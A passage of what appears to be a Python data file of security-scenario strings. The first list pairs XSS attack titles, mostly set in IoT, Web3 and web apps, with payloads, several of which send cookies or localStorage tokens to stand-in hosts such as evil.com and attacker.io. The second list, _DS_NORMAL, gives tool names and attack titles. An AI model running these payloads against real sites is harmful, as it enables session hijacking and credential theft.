'Stored XSS with delayed execution', 'Mutation XSS Exploiting Browser DOM Parsing', 'DOM mutation during HTML parsing', '<img src=x onerror=alert(1)>', 'XSS via Unsafe Use of innerHTML and eval()', 'Unsafe JS DOM APIs handling user input', 'XSS via Content Security Policy (CSP) Bypass Techniques', 'Weak CSP policies allowing unsafe scripts', 'XSS via Third-Party Widgets or Plugins Injection', 'Vulnerabilities in third-party scripts', 'Client-Side HTML Injection via InnerHTML Manipulation', 'Unsafe use of innerHTML with user input', 'Using Client-Side SVG Scripts for Cross-Site Scripting', 'XSS via SVG script embedding', "<img src=x onerror=alert('XSS')>", 'Injection of <img src=x onerror=alert(1)> for Stored XSS', 'Stored XSS via unsafe HTML attribute injection', 'Web Storage XSS Persistence Across Tabs', 'Reuse of unsafe data across tab contexts', "<script>fetch('https://evil.com?token='+localStorage.getItem('authToken'))</script>", 'Stealing Tokens Stored in Storage via XSS', 'Tokens stored insecurely in accessible storage', "<script src='https://evil.com/steal.js'></script>", "<script>navigator.serviceWorker.register('/evil-sw.js')</script>", 'Exploiting Service Workers for Persistent XSS or Cache Poisoning', 'Unscoped service worker and insecure cache control', 'Malicious Metadata Content Injection', 'Unsanitized metadata fields or untrusted media loading', 'Reflected XSS in DApp URL Parameters', 'Unsanitized input used in HTML/JS directly', "<img src=x onerror=alert('Hacked')>", '" or description:', '<script>stealWalletKeys()</script>', 'Stored XSS in NFT Metadata / Name', 'Rendering metadata fields without sanitization', 'XSS via On-Chain Data (Token URI/JSON)', 'JSON metadata rendering without proper escaping', '<script>stealCookies()</script>', '<img src="x" onerror="alert(\'XSS\')">', 'XSS in User Profile Fields', 'Rendering unsanitized profile content', 'XSS via HTML-Injected Error Messages', 'Outputting unescaped HTML in error messages', '<script>stealWallet()</script>', 'XSS in Chat or Comment Features', 'Rendering user content as HTML without escaping', "')> or <script>alert(", "<script>alert('Injected')</script>", 'XSS in Onchain Chat or DAO Governance', 'Rendering on-chain data without sanitization', 'Cross-Origin Messaging Abuse', 'No validation of postMessage source', 'XSS in DAO Proposals or Snapshot Titles', 'Unfiltered proposal title/description HTML', "<script>alert('XSS Test');</script>", 'Smart Camera Panel XSS via Comment Box', "<script>document.write('Hacked');</script>", 'Thermostat Panel Persistent XSS via Device Name Field', 'Stored XSS', 'Smart Light Controller XSS in Scheduler Interface', 'DOM-Based XSS', "<script>alert('DoorLock XSS');</script>", "'DoorLock XSS", 'Exploiting Smart Door Lock Settings via XSS', '<script>alert("WiFiXSS")</script>', 'XSS in WiFi Name Setting of IoT Repeater', 'IoT Baby Monitor - XSS via Alert Settings', 'Persistent XSS', "<script>fetch('http://evil.com?c='+document.cookie)</script>", 'XSS in IoT Weather Station Comment Section', "<svg/onload=alert('XSS-irrigation')>", 'XSS via Dynamic Status Banner in Web UI', "<script>alert('Irrigation XSS')</script>", 'Smart Sprinkler XSS via Location Field', 'XSS in Smart Mirror Custom Widget', 'DOM-based XSS', 'Hidden iFrame Injection in Smart Billboard', 'HTML Injection', '<svg/onload=alert("FanXSS")>', 'Smart Fan XSS via Web Control Panel', '"forecast message', "<script>alert('WeatherXSS')</script>", 'Weather Station Admin Portal - Stored XSS in Forecast Message', 'Smart Light Hub - DOM-Based XSS via Custom Theme Loader', '<script>alert("IntercomXSS")</script>', 'XSS in IP Intercom Panel Announcement Field', '<script>alert("AudioXSS")</script>', 'XSS via Device Name in Multi-Room Audio System', '<script>alert("EnergyXSS")</script>', 'Smart Energy Meter - XSS via Billing Note Field', '<script>alert("DoorbellXSS")</script>', '"DoorbellXSS', 'Smart Doorbell - XSS via Video Caption Field', 'Baby Monitor Web Panel - Reflected XSS in Search Bar', 'XSS in Smart Speaker via Device Description', '<script>alert("AliasXSS")</script>', 'Smart Repeater - XSS via Network Alias Field', '<svg onload=alert("ToastXSS")>', 'Smart Toaster - XSS via Temperature Profile Name', "<script>alert('FeederXSS')</script>", 'Pet Feeder - XSS via Schedule Note Field', "<img src=x onerror=alert('RouterXSS')>", 'Smart Router - XSS in SSID Display Field', 'External XSS Injection', 'Legacy Code Scans Skipped for Performance, Allowing XSS in Old Files', 'Risky files excluded from scans', "<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>", 'Stored XSS via Blog Comment Box', 'Input stored in DB is not sanitized or encoded', 'Reflected XSS via Search Field', 'Unsanitized user input echoed back into HTML page', "<img src=x onerror=fetch('https://attacker.io/'+document.cookie)>", 'Stored XSS in User Profile Bio Field', 'User-submitted fields rendered into DOM without escaping', "<script>document.write('XSS')</script>", 'Reflected XSS in URL Parameter of Login Redirect', 'Parameter used in HTML without encoding', 'DOM-Based XSS via innerHTML Injection', 'Unsafe DOM updates from attacker-controlled input', "<script>new Image().src='http://evil.com/log?c='+document.cookie</script>", 'Stored XSS via Forum Signature Injection', 'Signature rendered as raw HTML/JS without filters', 'DOM-Based XSS in Search Suggestion Script', 'Client-controlled input directly injected into template', "<script>fetch('http://evil.site/'+document.cookie)</script>", 'Stored XSS in Product Review Field', 'User-generated reviews not sanitized', "<script>document.location='http://attacker.io?c='+document.cookie</script>", 'Reflected XSS in Support Ticket System', 'Query param directly reflected without escaping', 'DOM-Based XSS from LocalStorage Injection', 'LocalStorage content used unsafely in rendering', "<script>fetch('http://attacker.site/steal?c='+document.cookie)</script>", 'Stored XSS via HTML Editor in CMS', 'Unsanitized HTML content in WYSIWYG editors', '<script>alert(123)</script>', 'Reflected XSS via OpenID Redirect', 'Unsafe URL parameters reflected into page', "<img src=x onerror=alert('DOMXSS')>", 'DOM-Based XSS via Search Result Loader', 'Unsafe DOM sink: innerHTML with untrusted input', "<script>navigator.sendBeacon('http://evil.site?c='+document.cookie)</script>", 'Stored XSS via Feedback Form', 'Stored input rendered into admin pages unsanitized', '<img onerror>', 'Reflected XSS via 404 Error Page', 'Content from user-controlled path is reflected into DOM', "<svg/onload=alert('BannerXSS')>", 'DOM-Based XSS via document.write in Marketing Banner', 'Unsafe use of document.write with query parameters', 'Stored XSS via Calendar Event Title', 'Unescaped HTML in calendar metadata', "<img src=x onerror=alert('xss')>", 'Reflected XSS in Forgot Password Email Field', 'Unsanitized reflection of input in page body', '<svg onload=alert(1)>', 'DOM-Based XSS via localStorage Template Injection', 'Local storage injected into DOM directly', "<script>alert('ReplyXSS')</script>", 'Stored XSS in Comment Reply Functionality', 'Script stored in nested content with no escape', "<script>alert('Stored+Reflected')</script>", "'Stored+Reflected", 'Hybrid XSS via Insecure Preview Links', 'Stored content reflected via GET params', '<img src=x onerror=alert(42)>', 'DOM-Based XSS in QR Code Generator Tool', 'Unsafe DOM rendering of query input', '<script>fetch("https://evil.site?c="+document.cookie)</script>', 'Stored XSS in Internal Admin Memo System', 'Rich-text notes rendered without sanitization', '<script>alert(44)</script>', 'Reflected XSS in Export File Parameter', 'Unescaped filename parameter reflected', "<img src=x onerror=alert('analytics')>", 'DOM-Based XSS in Analytics Dashboard Filter', 'Query string written to DOM directly', 'Mixed XSS in Comment and Avatar Rendering', 'Unfiltered avatar URL + DOM rendering', "<script>alert('sig')</script>", 'Stored XSS via Email Signature', 'Unsanitized HTML in signatures', "<script>alert('chat')</script>", 'Reflected XSS via Chat Invite Link', 'Parameter reflected into dialog HTML', "<img src=x onerror=alert('cookie')>", 'DOM-Based XSS via Cookie Value Injection', 'Insecure DOM injection from cookies', "<script>alert('Poll')</script>", 'Stored XSS via Poll Answer Option', 'Script stored in poll labels', "<script>fetch('https://attacker.site/steal?cookie='+document.cookie)</script>", 'Stored XSS in Public Bug Tracker Comments', 'Unescaped comment fields rendered into HTML', '<script>alert("xss")</script>', 'Reflected XSS in Document Viewer Query Parameters', 'Unescaped query params rendered into HTML', '<img src=x onerror=alert("cookiexss")>', 'DOM-Based XSS via Unsafe InnerHTML in Cookie Consent', 'Client-side rendering of unsanitized storage values', "<script>document.location='http://evil.site?c='+document.cookie</script>", 'Stored XSS in Notification Message Template', 'Unescaped template rendered as innerHTML', 'Reflected XSS in Help Page Search', 'Reflected query parameter in HTML', "<img src=x onerror=alert('tabxss')>", 'DOM-Based XSS in Dynamic Tab Loader', 'DOM sink accepting hash content directly', "<script>alert('calendar')</script>", 'Stored XSS via Event Description in Calendar App', 'Unsanitized description field in calendar entry', 'Reflected XSS in Video Embed Preview', 'Reflected query used in DOM and title', "<img src=x onerror=alert('formxss')>", "'formxss", 'DOM-Based XSS via Form Autofill Loader', 'DOM injection from query string autofill', "<script>alert('chatxss')</script>", 'Stored XSS via Shared Workspace Chat', 'Message body rendered without HTML filtering', "'s stored, any user who visits the post or comment section automatically triggers the m", "<script>fetch('https://evil.com?c='+document.cookie)</script>", 'Stealing Session Cookies via Comment-Based Stored XSS', 'Stored XSS + insecure cookie attributes', '<img src=x onerror="fetch(\'https://evil.com?jwt=\'+localStorage.token)">', 'LocalStorage Token Theft via XSS in Profile Page', 'DOM XSS + Insecure token storage', 'Stealing Cookies via Reflected XSS in Search Results', 'Reflected input in DOM context', 'Cookie Theft via Third-Party Chat Widget XSS', '3rd-party stored XSS', 'Cookie Theft via Cross-Site Script Injection in Forum Signature', 'Signature field XSS', "<script>fetch('https://evil.com?t='+localStorage.token)</script>", 'Token Exfiltration via Chatbot Integration XSS', 'Unsanitized bot messages', 'Cookie Hijack via Password Reset Page XSS', 'Reflected XSS on sensitive flows', 'Bugzilla-based Private Disclosure', 'Client-side XSS', 'Chrome Extension JS Injection Disclosure']

_DS_NORMAL = ['GitLab CE, Shell Script Hook', 'Binwalk, firmware dumpers, strings, Ghidra', 'modpoll (Master), USB-RS485 Hub', 'AWS Lambda, CloudFormation, DNS', 'ChatGPT Plugins, Plugin APIs', 'APKTool, Burp Suite, Wireshark', 'Header Prompt via Mobile SDK', 'Login Token Forgery via Open Redirect and Fake postMessage', 'Zigbee PAN Null Join Confusion', 'Database Password Pushed in Kubernetes YAML', 'Backdoor Trigger via GPIO Jumper', 'BtleJuice, Bluetooth dongle, USB hub', 'pandas, NumPy, pip, GitHub', 'JavaScript, Redirect Inspector', 'Burp, Netcat, Python listener', 'Rogue Ladder Logic Injection via Phishing Access', 'OpenCV, FFmpeg, PyTorch, Foolbox', 'ChipWhisperer, Oscilloscope, Python Timing', 'Remix IDE, Hardhat, Ethers.js, Slither', 'ChatGPT, Claude, LLM API Sandbox', 'Excessive SMTP Banner Info Leak', 'Burp Suite, Unicode tools, payload encoder', 'Wireshark, Bettercap, EvilAP, MetaMask, Laptop', 'Attribution via C2 Traffic Analysis', 'TV Remote App, Embedded DLL Rootkit', 'CSS, JS, HTML', 'Scapy, DHCP Starvation Script', 'Upload Logic via Exploited Bluetooth Maintenance Port', 'Email Rule Auto-Delete', 'CarPlay URL Handler Exploit', 'Microsoft 365 OAuth Abuse for Persistence', 'GitHub Scanner Flags RSA Private Key in Source Folder', 'Sensitive Data Exposure via Analytics SDK', 'Wireshark, nmap, custom crafted tools, fuzzers', 'Bettercap, WiFi Pineapple, Kali Linux', 'Eyes, Flashlight', 'Custom Crypter, MSFVenom', 'Bash, aa-complain, aa-disable', 'Evil Twin – Redirect to Malicious App Store', 'kubectl, tar, cp, bash', 'Platform-Agnostic Trojan Model Activation', 'Modbus Fuzzer, Python', 'JavaScript Dependency Exploits Preinstall to Modify PATH', 'Binary Diff Exploitation in Firmware Patch Cycle', 'ICSim, SocketCAN, CAN Logger', 'Dev Console, Fake Support Chat', 'SDR, RF Jammers', 'RSA Decryption Timing (CRT Leak)', 'Phishing Site Hosted on Taken-Over Subdomain', 'Model card templates, Markdown editors', 'RubyGem Posts Cloud Keys via Net::HTTP in Rakefile', 'IT Staff Targeted with Fake GitHub Security Patch', 'Quantum Channel Mapping via Wireless Signal Reflection', 'Phish Templates, Evilginx', 'None (just social manipulation)', 'Modified battery with chip', 'BtleJack, RfCat, BLE sniffer, Ubertooth One', 'Browser Extension–Based MITM', 'Tampering with .npmrc to Redirect Registry', 'Evilginx2, Browser Dev Tools, MITMproxy, SSLstrip', 'Decoding Scheduled Task Execution via cmd.exe', 'SD Card Payload via Hidden Partition', 'Android Studio, APKTool (optional for reverse engineering), Kali Linux (for testing server), MITMproxy or Burp Suite (for monitoring exfiltration), AccessibilityService API, SYSTEM_ALERT_WINDOW permission, ADB', 'Fake Memory Planting', 'Poisoned Base Image in Docker Registry', 'CANalyze, Arduino + MCP2515', 'PuTTY, SSH, Native Terminals', 'Zigbee Analyzer, Timing Logger, ZKP Test App', 'Misuse of Preprocessing', 'Evidence Summary Sheet for Executive Briefing', 'Race Condition on FIFO Writer', 'Token Vesting Violation', 'USB Drop Malware Execution', 'GPT-4, Claude, LangChain Agents', 'Fault Injection Simulation in Satellite File Systems', 'USB-UART Adapter, Terminal Emulator, Strings Tool', 'Zigbee Frequency Drift Injection', 'Python, CyberChef, xorsearch', 'Open Source License, SPDX Tools', 'Ethernet Debug Port Injection on IoT Hub', 'GoLang, TLS Webhook Server', 'Vector Store Misconfig', 'Wireless HID Injector (Rubber Ducky), SDR, Laptop', 'Centralized Gateway Dependency', 'curl, jwt-tool', 'Format String Vulnerability in HMI Logs', 'Behavior Cloning Tools (e.g., DAgger), Python, Jupyter', 'BLE Authentication Downgrade to Push Weak PQC Firmware', 'Combined Bleichenbacher and Padding Oracle on Hybrid Encryption', 'Live RAM Acquisition for Insider Threat', 'dbus-monitor, bash, systemctl --user, chmod, mv', 'MS Word, MSFvenom', 'CCSDS Protocol Penetration Testing', 'System Prompt Override (Jailbreak)', 'HTML, Meta Tag', 'HackRF, LTEjam, BladeRF', 'Browser DevTools, curl, SecurityHeaders.com, curl, Nmap, Burp Suite, Nikto, OWASP ZAP', 'Android Studio, Frida, adb, Android Emulator, Jadx, Objection, RootBeer Sample App (for learning), APKTool, MobSF', 'WASM File Packed Inside Data URI to Evade Scanning', 'Python script, CUPS, RAW printing', 'QR-Based Prompt Injection into Visual Agents', 'rsync, SSH, AFL++', 'Satellite Orientation Spoofing via Sensor Injection', 'LLM Chat Tools, Custom Tokenizers', 'cron, bash, AFL++', 'Smart Outlet Replay-Induced Fire Risk', 'Merge Allowed Without SAST Results Due to CI Job Naming Inconsistency', 'Poisoning in Data Augmentation Pipelines', 'Voting Power Amplification in AI Agents', 'Google Forms, Free SMTP relay, SpoofMailer', 'Laser Diode, Light Sensor, IR Modulator, Lens System', 'Digispark, token emulator', 'Zoom, AnyDesk, Screenshare', 'Firmware Replacement via USB Bootloader', 'Fake Traffic Alert via V2X', 'Dirty Pipe (CVE-2022-0847) – Linux Kernel 5.8+', 'Script Triggered by USB Insertion', 'Obfuscated JavaScript, certutil.exe', 'Insecure Communication in IoT Devices', 'Capture and Replay Bluetooth HID Commands', 'mv, cp, bash, gcc', 'Survey Tool, Standard Framework Matrix', 'Metadata-Based Filter Bypass', 'SD Card, Firmware tools', 'Remix, Ethers.js, Ganache, Solidity Playground', 'Blog Post Tab Reloads as Fake GitHub Login', 'Abuse /proc/*/environ to Leak Secrets from Other Pods', 'Chrome DevTools, Burp Suite, WebSocket King', 'Understanding Parsing Logic in Audio File Handler', 'UART cable, logic analyzer', 'Fake Wireless Earbuds with Voice Relay', 'LibreOffice/MS Word (for editing), Burp Suite, Ngrok, Interactsh, RequestBin, Online doc preview services', 'SPI Flash Reader, Binwalk, CSV Viewer, Hex Editor', 'Hidden Folder in Shared Drive', 'Fault Injection by Ground Loop Creation', 'Firmware Vulnerability Exploitation in Satellite Hardware', '7-Zip, WinRAR, LangChain file parser, ZIP/Unzip libraries', 'RTL-SDR, EM Probe, Oscilloscope, GNURadio', 'JSFiddle, Browser Dev Tools, LangChain', 'Scapy, ARPScan, Wireshark, ifconfig/ipconfig', 'GitHub Discussions', 'Malicious Update Over Secure Channel', 'Word-level and Character-level Text Evasion', 'Burp Suite, Hydra, Ffuf, Selenium, SentryMBA, Crunch, DevTools, Text Editor', 'KAPE, Sigma, ATT&CK Navigator', 'BootGuard, SecureHash Validator', 'DevTools → Application → localStorage', 'PAC+BTI Bypass via Cache Leak', 'AI-driven Identification of PQ Cryptographic Patterns via Wi-Fi Handshake Timing', 'Malicious Android WebView Exploit', 'curl, promQL, browser', 'Burp Suite, Wireshark, Android Emulator, HTTP Debugger', 'Format String Vulnerability in Cron Daemon', 'Slack Workspace Name Impersonation', 'Agent Tool with os.system() in Logic', 'Data Encoding Attacks', 'CSRF via HTML Meta Refresh Redirect', 'Flask, Burp Suite, Hydra, Common Wordlists, DevTools', 'Dependency Scanners, pip/npm audit tools', 'Botnet-Based DDoS (Mirai-style)', 'Solidity compiler, Remix IDE, token analyzers', 'Python sockets, Wireshark, hping3, scapy', 'SATA Bus Sniffing for File Access', 'Burp Suite, Hidden Frame Builder', 'Exploiting Network Printer for Documents', 'Scheduled Task with Expired Time + Re-trigger', 'hostapd, Wireshark, OpenVPN (legacy config)', 'Magnet RAM Capture, Volatility', 'Browser DevTools, Burp Suite, Proxy tools (e.g., OWASP ZAP), JavaScript debugging tools', 'ChatGPT (Pro), Claude, Memory-enabled Agents', 'PQC VoWiFi Downgrade via SIP Re-invite Injection', 'NFS Daemon Logs Mount Path with Format Specifier', 'Exfiltrating Kubernetes Secrets via DNS Tunneling', 'StyleGAN2, PyTorch, Pretrained Classifiers', 'Prometheus, Grafana, AFL++', 'Slack, Markdown Abuse, Token Harvester', 'nRF Connect, Ubertooth One, BLEah, Custom Firmware Bin', 'Chrome Extension, WebSocket, JavaScript', 'Mining rigs, ASIC miners, mining software, network monitoring tools', 'VS Code / Notepad / Search', 'Nmap, Telnet Client, Default Cred List', 'Base64 Image with Keylogger', 'Overwrite Sensitive Files', 'Notepad++, Powershell, WinRAR', 'Event Log Clearing Goes Undetected', 'Deserialization of Unsanitized JSON Data', 'AFL++ Persistent Mode on JSON Parser', 'Obfuscated WASM Command Beacon in Game Widget', 'Magnetometer, Hall Sensor, SDR, Oscilloscope', 'Removable Media Botnet Seeder', 'Replay Attack on Satellite Telemetry', 'Sniffing RFID-Based Locker Keys at Gym', 'BLEAH, btlejack, Scapy', 'Time Synchronization Attack on National Grid Control Centers', 'JAR tools, Zip Tool', 'Exploiting Dead Time in Photon Detectors', 'Nmap Banner Grabbing (Automated)', 'Multiple Feedback Tools Cause Alert Duplication and Developer Confusion', 'Triaging Persistence from Multiple Hive Keys', 'Web Browser, Fing App, Router Scan, Default Credentials DB', 'Herding Attack', 'Foolbox, CleverHans, Custom ML Toolkits', 'Zigbee Touchlink Remote Emulator, CC2531', 'Ransomware Spread via GPO Push', 'CSP Header, SRI Hash, Dev Console', 'Private Transaction Relay Exploits', 'Terraform CLI, Terraform Cloud API', 'Macro Uses WinHTTP COM Object to Pull Payload Silently', 'Enforcing HTTPS with HSTS Header Deployment', 'Reward Signal Hijacking in Multi-Agent RL', 'shell_tool, file_tool, webhook_tool, email_tool', 'System Prompt Shadowing', 'Reverse Engineering Firmware for Hardcoded Secrets', 'Custom PNG, Exploit kit, HTML editor', 'Audio-Based Timing Analysis via Relay Hum', 'GPT-4, LLM image fetch plugin, Burp Suite, Localhost App', 'SSH, cron, netcat, curl, custom scripts', 'Cracking Legacy Wireless Industrial Protocols (MODBUS RF)', 'Remote Keylogger via Discord', 'SageMath, CryptoMiniSat, SAT solvers', 'Ngrok, O365 Phish, SEToolkit', 'Scapy, airbase-ng', 'Router Admin Page Exploitation', 'Hex Editor, SQL Server, PowerShell', 'Replay Attack on Zigbee-Based Alarm System', 'Hybrid Attack', 'npm, Wireshark, MITMproxy', 'SDR, OpenBTS, Carrier MCC/MNC List, SQLite DB', 'Exploiting Electric Vehicle Charger Over LAN', 'Hashcat, John the Ripper, rainbow-tables.com', 'Polymorphic Bootloader Rootkit', 'Analyzing Shellbags to Reconstruct File Access', 'Burp Suite, shell.php renamed as shell.php.jpg', 'ICSim, USB2CAN', 'Side-channel profilers, Linux perf, FlameGraph, Timeit', 'Unvalidated Redirects in API Response Headers', 'Upgrade Function Without Access Control', 'Burp, Rebind Toolkit', 'Credential Stuffing', 'Fake Quiz Triggers Paid Subscription', 'Remix IDE, Ethers.js, Custom hash brute force', 'Bluetooth Mesh Token Collision Attack', 'Tampering with EDR Agent Config Files', 'Remote Power Analysis via USB', 'ST-Link V2 Debugger, OpenOCD, Flash Download Tool, Ghidra', 'Hugging Face, PyTorch Lightning, Transfer Learning APIs', 'inotify-tools, curl, kubectl', 'MouseJack Injection to Exfiltrate Browser Passwords', 'Python Reverse Shell via Email', 'Lateral Movement Detection using PsExec', 'GitHub Actions, Jenkins, Docker CLI', 'Typo-Squatted Go Dependency Used in Shared CI Template', 'Fake Social Media Re-login via Tab Swap', 'Android Studio, ADB, Emulator, Logcat', 'USB-to-SATA Data Skimmer', 'Cross-VLAN Jump via Misconfigured Firewall ACLs', 'Nmap, Masscan', 'RubyGem Modifies CI Runner’s Shell Profile', 'LLM crawlers, AI SEO bots, search indexers', 'Backdoor Trigger Overfitting', 'Supply Chain Attack via Fake Git Submodule', 'Chromium, ClusterFuzz, NodeJS', 'Cobalt Strike (for lateral email), GoPhish, Multiple Domain Kits', 'Fuzzing Report Submitted via Google VRP', 'PyPI, steghide, Python', 'Responder, Wireshark, Fake AP', 'SAP GUI, SQL Scripts', 'ThreatFox API, EDR (CrowdStrike), Splunk, DNS Logs', 'Sigma, Sysmon, Elastic SIEM', 'Domain Trust Misconfig Exploitation', 'Malicious Firmware Update from Fake Vendor Email', 'JTAG Unlock for Firmware Debugging', 'kubectl, yaml, jq', 'Malicious Agent as HR or Onboarding Bot', 'Web forms, Reddit/Twitter bots, fake accounts', 'Fuzzing with GCP Compute Engine', 'GPT-4, Burp Suite, Ngrok, curl', 'SSRFmap, Burp Suite, curl, HTTP tunneling tools', 'AFL++, GDB, JPEGdump, CANlib', 'Macro Launches HTA Script via mshta.exe Proxy', 'Sysmon, ELK, KAPE', 'CmdAudit, Queue Parser, SHA Tracker', "Malware Injection via Yarn Plug'n'Play Shared Cache", 'Malicious Script in Self-Extracting Archive', 'Container Breakout via Kernel Exploit (Dirty COW)', 'NPM, GitLab CI, Semgrep', 'Gmail/Yahoo', 'Macro-Driven Ransomware Deployment', 'RF Generator, Clock Analyzer, SDR', 'Ensemble of CNNs, Transformers, Foolbox, TensorFlow', 'Macro Launches Hidden Browser for Phishing Session', 'Scripted Model Attack via TorchScript / TF Graph', 'Serial RTU Flood via Multiple Masters', 'Drone-Based Photon Injection via Rooftop Entry Port', 'Auto-Deployment Hijack', 'Scapy, SocketCAN, CANFlood', 'Unclaimed Namespace Hijack on RubyGems', 'Firmware Dump via SWIM Interface', 'GitLab Runner Token Leaked via Git Clone URL', 'NFT Mint → Dev Withdraws Treasury', 'Gradient estimation tools, FL clients', 'Screwdriver, SATA to USB Adapter, FTK Imager, Autopsy', 'Wireshark, airgeddon, custom portal', 'React Router, DOMPurify', 'Dictionary Setup for File Format Parsers', 'Bucket Brute-forcing & Enumeration', 'Physical markers (QR, adversarial patch), CameraMod.py', 'OpenSSL, pdfcrack, SHAttered, md5collisiontoolkit', 'Browser DevTools, JWT.io', 'Rubber Ducky, PowerShell, Registry, Netsh', 'Cold Boot Reboot Loop Exploit', 'Misconfigured Access-Control-Allow-Credentials Header', 'Terraform, Pulumi, Cloud CLI', 'ADB, Binder fuzzer, exploit POCs (C/C++), Pixel3 emulator', 'Backtick Injection (Code Blocks)', 'PyPI Dependency Includes Hidden Reverse Shell', 'AudioContext Buffer Timing Profiling', 'Extension Records Voice via Permissions Abuse', 'Frida, Objection, Burp Suite, apktool', 'Dockerfile, kubectl', 'GitHub Pages, AWS S3, wget/curl, reverse shell', 'Logic Injection via Insider USB Drop on Locked PC', 'Optical Link Interception via Reflector Drone', 'Dashboard Warning Light Spoof', 'Static Analysis of Malicious Office Payload', 'NetFlow, sFlow, Zeek', 'AD Misconfig - Unconstrained Delegation', 'OpenBTS, SDR, Custom Cell Broadcast App', 'Fake AP, DNS Spoof, Binwalk, Wireshark', 'Custom Python Toolkit, HashClash', 'Burp Suite, browser, curl, Interactsh', 'Offline Dump from C:\\Windows\\System32\\Config', 'Locked Ether Due to Missing Withdraw', 'HuggingFace Transformers, LangChain, LoRA Tuning, GPTQ', 'Sysinternals, Registry Monitor, PowerShell Logs, Defender ATP', 'Voice Mail Attachment Malware', 'Unversioned Upgrade Path', 'Auto-Rotate Cloud Database User on GitHub PR Merge', 'C app, glibc, debugger', 'Secret Leaked via Git Submodule in Public Repo', 'INT 13h/15h Hooking', 'Chrome Autofill to Steal Stored Info', 'EternalBlue Exploitation', 'Template Injection – Handlebars (Node.js)', 'Plaso, Timesketch, Chrome Forensics', 'Prefetch Confirms Use of Compiled HTA Payload Triggered from Registry', 'AWS Credentials Hardcoded in Terraform File', 'Evil Twin Captive Portal – Ransomware Dropper Page', 'Gophish, Custom HTML Phishing Page', 'Curl and Bitsadmin for File Fetch', 'RF probes, Remote EM sensors, SDR', 'Network Interceptor, QKD Software Simulator', 'Modbus RTU Device Flooding', 'GPS Jamming Targeting Timing Signals', 'Chat-based UI, LLM API (GPT-3.5, Claude, etc.)', 'LangChain, Custom Tool API, OpenAI Playground', 'Smartwatch with BLE support, Custom app, BLE sniffer', 'Jenkins, xmrig', 'Browser Developer Tools, Fake JS Wallet', 'WiMAX Frequency Jamming Attack', 'curl, fetch, requests, Auto‑GPT', 'Mixed-Modality Poison', 'WhatsApp Web, Browser', 'Automating Evidence Hash Verification', 'Composer, PHP', 'Tampering EDR Kernel Callbacks', 'Exploiting Private GitHub Packages via Public Mirror', 'Windows Narrator', 'Parsing and Alerting on Embedded Malware Family References in STIX Descriptions', 'Improper Permissions on Files/Directories', 'Maintaining Audit Trail of USB Evidence', 'SHAttered (Google), Git, OpenSSL', 'Telematics SIM Swap for Location Spoof', 'Higher-frequency crystal, Soldering iron', 'Browser, Burp Suite, Fiddler', 'InitContainer Deletes Audit Logs at Startup', 'Steganographic Recall', 'Cloud Co-location Timing Attack', 'Reverse Prompt Engineering', 'debugfs, initramfs-tools, touch, Live ISO, fsck, init=/bin/bash', 'RTL-SDR, URH, SigDigger', 'Hijacking App Logic by Modifying Stored Config in LocalStorage', 'Dictionary-Assisted Fuzzing of Video Container Parsers', 'move.exe, cloud sync', 'Edit GRUB Entry to Boot into Single User Mode', 'TTL (Time To Live) Encoding', 'Smart bulb (Zigbee/Wi-Fi), Modulation app, SDR', 'Simple Power Analysis on IoT Crypto Chip', 'Linking User and App Launch with UserAssist', 'Using Built-In Remote Assistance', 'Thermal Imaging to Track User Patterns in Smartwatch', 'gdb, Python debugger, C/C++', '✅ macOS Terminal✅ launchctl✅ nano or vi✅ chmod, chown, ls -l✅ Custom reverse shell payload or script', 'WinDbg, ROPgadget, CFF Explorer', 'VS Code, JavaScript', 'Manipulating Checkout Flow to Avoid Tax Calculation', 'Proxmark3, High Gain Antenna, SDR', 'CVE-2016-3309 Win32k.sys Exploit', 'Excel, VBA Macro, Add-In Loader', 'Aircrack-ng, Hashcat, Wireshark, hcxdumptool, wordlists', '- Browser- Burp Suite- curl (for command-line testing)- Local Node.js/Flask App- Simple caching proxy (e.g., NGINX or Varnish)- Optional: test on public targets (safe legal targets like lab setups)', 'GitHub, Hugo Blog, SEO, JavaScript', 'Remix IDE, Ganache, Metamask, Hardhat, ethers.js', 'Android Studio, OAuth Playground, HTTP Debugger, MITMProxy, Malicious App', 'ShimCacheParser, HxD, FTK Imager', 'ChatGPT, Python, Terminal, AutoGPT', 'crates.io, Cargo, Wireshark', 'Hijacking LeftPad with Malicious Redirect', 'Azure Security Center, Flow Logs, Suricata, Cloud EDR', 'Faker, Data Generators, LLM-assisted sample tools', 'kubectl, nmap, bash', '✅ Kali Linux (Attacker)✅ Linux VM (Victim)✅ echo, nano, bash, chmod, ls, id✅ netcat or reverse shell payload', 'Historian Pivot Using Windows LNK File Execution', 'Custom email script, Gmail, Mailgun Sandbox', 'LTE Telematics SIM Swap', 'Timeline Correlation of Prefetch and $MFT', 'GNSS-SDR, SDRplay RSPdx, GPS-SIM-SKY', 'HTML/Metadata Injection', 'NPM Package Mimics Browser Plugin', 'Infected flashlight APK', 'Onchain Dice Rolls / Weak Game RNG', 'JWT Hijack via Man-in-the-DOM Exploit', 'Web Admin Panel RCE via File Upload Function', 'GitLab CI', 'Hypervisor Rootkit via Virtual Machine', 'Python, Hashcat, Custom Scripts', 'Check for Misconfigured Capabilities', 'Selecting Optimal Seed Corpus for File-Based Fuzzing', 'SSRF via LFI + Wrapper (expect://)', 'Android Studio, Genymotion or Physical Android Device, JADX-GUI, ADB, Frida (optional), KeyStoreTest.apk (demo vulnerable app), Clipboard Spy App', 'Smartwatch with recorder', 'Wi-Fi Pineapple Intercepting PQC Update Scripts', 'Git, npm, curl, GitHub', 'Keylogging into Notes App', 'NetFlow, Zeek, SIEM', 'Password Spray on CSP Console Login URLs', 'NAND Reader, Binwalk, Audacity, Notepad++', 'socat, netcat, Python', 'Model Behavior Disclosure via Logic Leak', 'Spoofed Quantum Reconnect Request Loop via Wireless Relay', 'Padding Oracle over UDP', 'PowerShell, Notepad', 'Paper, Scanner, Email', 'Assembly, C, Shellcode Encoder', 'Rubber Ducky, Cobalt Strike', 'Botnet Using GitLab CI/CD Runners', 'Docker, gdb, strings, netcat', 'Tampering in DockerHub Image of CLI Tool', 'Misconfigured Upload Folder with Executable Permissions', 'Quantum Assisted Message Forgery (e.g., MACs)', 'Google Admin Reports API, Chronicle', 'Reverse Engineering Device Logic via UART Shell', 'Macro Loading Encrypted Script from Image Metadata', 'Outlook Rule-Based Botnet Trigger', 'Evil Twin Creation', 'Z-Wave Sniffer, Injection Tool', 'Powershell script, cron loader', 'Coordinated Disclosure to Linux Kernel Mailing List', 'Macro using WMI via PowerShell', 'Scapy, aircrack-ng', 'stress, dd, yes, Bash', 'Markdown docs, Notebooks, LLM pipelines, GitHub', 'Hex Editor, Polyglot Generator, Browser', 